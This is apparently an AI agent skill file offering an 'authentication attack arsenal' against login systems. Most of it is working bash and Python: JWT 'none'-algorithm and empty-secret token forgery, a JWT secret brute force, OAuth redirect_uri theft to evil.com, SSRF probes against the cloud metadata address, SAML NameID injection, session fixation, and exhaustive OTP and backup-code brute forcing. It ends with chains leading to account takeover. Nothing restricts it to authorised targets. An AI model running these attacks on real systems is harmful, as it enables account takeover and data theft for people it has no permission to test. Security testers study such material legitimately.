---
name: auth-bypass
description: "Invoke this skill when authentication is involved: login pages, JWT tokens, OAuth flows, API keys, session cookies, MFA. Covers modern auth attack arsenal: JWT algorithm confusion, OAuth implicit flow abuse, SAML injection, MFA bypass, session fixation, cookie manipulation."
---

# auth-bypass: modern authentication attack arsenal

## Decision tree

```
Auth mechanism found
├── JWT token (Authorization: Bearer eyJ...)  → Section A
├── OAuth 2.0 / OIDC (redirect_uri, code=)   → Section B
├── SAML (SAMLResponse, SAMLRequest)          → Section C
├── Session cookie (PHPSESSID, JSESSIONID)    → Section D
├── API key (X-API-Key, ?api_key=)            → Section E
└── MFA (OTP code entry)                      → Section F
```

## A. JWT attacks

```bash
# 1. Decode and inspect token
TOKEN="eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJzdWIiOiJ1c2VyMTIzIn0.xxx"
echo "$TOKEN" | cut -d'.' -f1,2 | tr '_-' '/+' | python3 -c "
import sys, base64, json
parts = sys.stdin.read().strip().split('.')
for i, p in enumerate(parts[:2]):
    p += '=' * (4 - len(p) % 4)
    try: print(['Header','Payload'][i], json.dumps(json.loads(base64.b64decode(p)), indent=2))
    except: print(['Header','Payload'][i], base64.b64decode(p))
"

# 2. Algorithm confusion: HS256 with public key as secret
# If server uses RS256, try signing with public key using HS256
python3 - "$TOKEN" << 'EOF'
import sys, base64, hmac, hashlib, json

token = sys.argv[1]
header_b64, payload_b64, sig = token.split('.')
header = json.loads(base64.urlsafe_b64decode(header_b64 + '=='))
payload = json.loads(base64.urlsafe_b64decode(payload_b64 + '=='))

# Modify payload: elevate role
payload['role'] = 'admin'
payload['sub'] = 'admin'

# Try "none" algorithm attack
new_header = base64.urlsafe_b64encode(json.dumps({"alg":"none","typ":"JWT"}).encode()).rstrip(b'=').decode()
new_payload = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
none_token = f"{new_header}.{new_payload}."
print(f"[*] 'none' alg token:\n{none_token}")

# Try empty secret signing
def hs256_sign(header_b64, payload_b64, secret=b""):
    msg = f"{header_b64}.{payload_b64}".encode()
    sig = hmac.new(secret, msg, hashlib.sha256).digest()
    return base64.urlsafe_b64encode(sig).rstrip(b'=').decode()

new_header_hs = base64.urlsafe_b64encode(json.dumps({"alg":"HS256","typ":"JWT"}).encode()).rstrip(b'=').decode()
new_payload_b64 = base64.urlsafe_b64encode(json.dumps(payload).encode()).rstrip(b'=').decode()
empty_token = f"{new_header_hs}.{new_payload_b64}.{hs256_sign(new_header_hs, new_payload_b64, b'')}"
print(f"\n[*] Empty secret token:\n{empty_token}")
EOF

# 3. jwt_tool automation (if installed)
jwt_tool "$TOKEN" -t "https://TARGET/api/profile" \
  -M at \
  -np 2>/dev/null | grep -E "(EXPLOIT|Success|200|admin)"

# 4. Brute force weak secret
python3 - "$TOKEN" << 'EOF'
import sys, hmac, hashlib, base64
token = sys.argv[1]
parts = token.split('.')
msg = f"{parts[0]}.{parts[1]}".encode()
sig = base64.urlsafe_b64decode(parts[2] + '==')

wordlist = ["secret","password","123456","admin","key","jwt","token","qwerty",
            "letmein","changeme","mysecret","private","supersecret","s3cr3t"]
for word in wordlist:
    candidate = hmac.new(word.encode(), msg, hashlib.sha256).digest()
    if candidate == sig:
        print(f"[!!!] JWT secret found: {word}")
        sys.exit(0)
print("[-] Common secrets not matched — try longer wordlist")
EOF

# 5. Test modified token against API
NEW_TOKEN="PASTE_MODIFIED_TOKEN_HERE"
curl -s -H "Authorization: Bearer $NEW_TOKEN" "https://TARGET/api/admin" -w "\nHTTP:%{http_code}"
```

## B. OAuth 2.0 / OIDC attacks

```bash
TARGET="https://app.target.com"

# 1. Implicit flow token theft (if redirect_uri not validated)
# Craft URL with attacker redirect_uri
EVIL_URI="https://evil.com/callback"
curl -sI "$TARGET/oauth/authorize?client_id=CLIENT_ID&redirect_uri=$EVIL_URI&response_type=token&scope=openid" \
  | grep -i location

# 2. Authorization code interception (state param missing/reusable)
curl -sI "$TARGET/oauth/authorize?client_id=CLIENT_ID&redirect_uri=TARGET_REDIRECT&response_type=code&scope=openid" \
  | grep -i "set-cookie\|location\|state"

# 3. SSRF via redirect_uri (internal services)
for ssrf_uri in "http://169.254.169.254/" "http://localhost:80/" "http://10.0.0.1/"; do
  code=$(curl -sI "$TARGET/oauth/authorize?client_id=CLIENT_ID&redirect_uri=$ssrf_uri&response_type=code" \
    -w "%{http_code}" -o /dev/null 2>/dev/null)
  echo "$ssrf_uri → $code"
done

# 4. scope escalation (request more than approved)
curl -s "$TARGET/oauth/authorize?client_id=CLIENT_ID&redirect_uri=REDIRECT&response_type=code&scope=openid+email+admin+read:all"

# 5. token reuse / refresh token not rotated
REFRESH="REFRESH_TOKEN_HERE"
curl -s -X POST "$TARGET/oauth/token" \
  -d "grant_type=refresh_token&refresh_token=$REFRESH&client_id=CLIENT_ID"
# Use the returned access token, then try refresh again
curl -s -X POST "$TARGET/oauth/token" \
  -d "grant_type=refresh_token&refresh_token=$REFRESH&client_id=CLIENT_ID"
# If still works → tokens not invalidated after use
```

## C. SAML injection

```bash
# 1. Decode SAMLResponse (base64 → XML → find NameID / attributes)
SAML_RESP="BASE64_SAML_RESPONSE"
echo "$SAML_RESP" | base64 -d | python3 -c "
import sys
from xml.dom.minidom import parseString
print(parseString(sys.stdin.read()).toprettyxml())
" 2>/dev/null

# 2. XML signature wrapping (XSW) — inject admin assertion
# Requires manual SAML manipulation:
# - Find <saml:Assertion> signed block
# - Duplicate it, modify role in copy, move original to extension
# - Server may validate wrong copy

# 3. NameID injection (if no signature validation)
# Modify NameID to admin user email
python3 - << 'EOF'
import base64, re

saml = """PASTE_DECODED_SAML_HERE"""
modified = re.sub(r'<saml:NameID[^>]*>[^<]+</saml:NameID>',
                  '<saml:NameID Format="urn:oasis:names:tc:SAML:1.1:nameid-format:emailAddress">admin@target.com</saml:NameID>',
                  saml)
print(base64.b64encode(modified.encode()).decode())
EOF
```

## D. Session attacks

```bash
# 1. Session fixation
curl -c /tmp/cookies.txt -b "PHPSESSID=FIXED_SESSION_ID" "https://TARGET/login" \
  -d "username=victim&password=KNOWN_PASS" -sI | grep -i "set-cookie\|location"
# If PHPSESSID unchanged after login → session fixation

# 2. Session token entropy check
for i in {1..10}; do
  curl -s -c /tmp/c$i.txt "https://TARGET/" -o /dev/null
  grep "SESSION" /tmp/c$i.txt | awk '{print $7}'
done | python3 -c "
import sys, math, collections
tokens = sys.stdin.read().split()
all_chars = ''.join(tokens)
freq = collections.Counter(all_chars)
total = len(all_chars)
entropy = -sum(c/total * math.log2(c/total) for c in freq.values())
print(f'Entropy per char: {entropy:.2f} bits (>4 = good, <3 = weak)')
print(f'Tokens: {tokens}')
"

# 3. Cookie flags check
curl -sI "https://TARGET/login" | grep -i "set-cookie" | \
  python3 -c "
import sys
for line in sys.stdin:
    missing = []
    if 'HttpOnly' not in line: missing.append('HttpOnly')
    if 'Secure' not in line: missing.append('Secure')
    if 'SameSite' not in line: missing.append('SameSite')
    if missing: print(f'[!] Cookie flags missing: {missing}')
    print(line.strip())
"
```

## E. API key attacks

```bash
TARGET_URL="https://api.target.com"
API_KEY="FOUND_API_KEY"

# 1. Test scope: what can this key do?
for endpoint in "/admin/users" "/admin/keys" "/internal/config" "/debug" "/metrics" "/_health"; do
  code=$(curl -s -H "X-API-Key: $API_KEY" "$TARGET_URL$endpoint" -w "%{http_code}" -o /tmp/api_resp.txt)
  size=$(wc -c < /tmp/api_resp.txt)
  echo "$endpoint → $code ($size bytes)"
  [[ $code == "200" ]] && cat /tmp/api_resp.txt | head -3
done

# 2. API key in different positions (some backends check only one)
for position in \
  "-H 'X-API-Key: $API_KEY'" \
  "-H 'Authorization: ApiKey $API_KEY'" \
  "-H 'Authorization: Bearer $API_KEY'" \
  "?api_key=$API_KEY" \
  "?key=$API_KEY" \
  "?token=$API_KEY"; do
  code=$(eval "curl -s $position '$TARGET_URL/api/admin' -w '%{http_code}' -o /dev/null")
  echo "$position → $code"
done
```

## F. MFA bypass

```bash
# 1. Rate limit on OTP (brute force 6-digit)
for otp in $(seq -w 0 999999); do
  r=$(curl -s -X POST "https://TARGET/verify-otp" \
    -b "session=SESSION_AFTER_PASSWORD" \
    -d "otp=$otp" -w "%{http_code}" -o /dev/null)
  if [[ "$r" == "200" || "$r" == "302" ]]; then
    echo "[!!!] OTP: $otp → $r"; break
  fi
  [[ $((otp % 100)) -eq 0 ]] && echo "Trying: $otp"
done

# 2. OTP reuse (is used OTP invalidated?)
KNOWN_OTP="123456"  # one already used
curl -s -X POST "https://TARGET/verify-otp" \
  -b "session=SESSION" -d "otp=$KNOWN_OTP" -w "\nHTTP:%{http_code}"

# 3. MFA step skip (direct access to post-MFA endpoint)
curl -s -b "session=SESSION_BEFORE_MFA" "https://TARGET/dashboard" -w "%{http_code}"
# If 200 → MFA step not enforced server-side

# 4. Backup code enumeration
for code in $(seq -w 10000000 10009999); do
  r=$(curl -s -X POST "https://TARGET/backup-code" \
    -b "session=SESSION" -d "code=$code" -w "%{http_code}" -o /dev/null)
  [[ "$r" == "200" ]] && echo "[!!!] Backup code: $code" && break
done
```

## Common chains

```
JWT none-alg bypass → access admin API → extract user data
OAuth redirect_uri manipulation → steal auth code → account takeover
Session fixation → victim logs in → attacker uses fixed session → ATO
MFA skip → access dashboard → privilege escalation
Weak JWT secret → forge admin token → full access
```
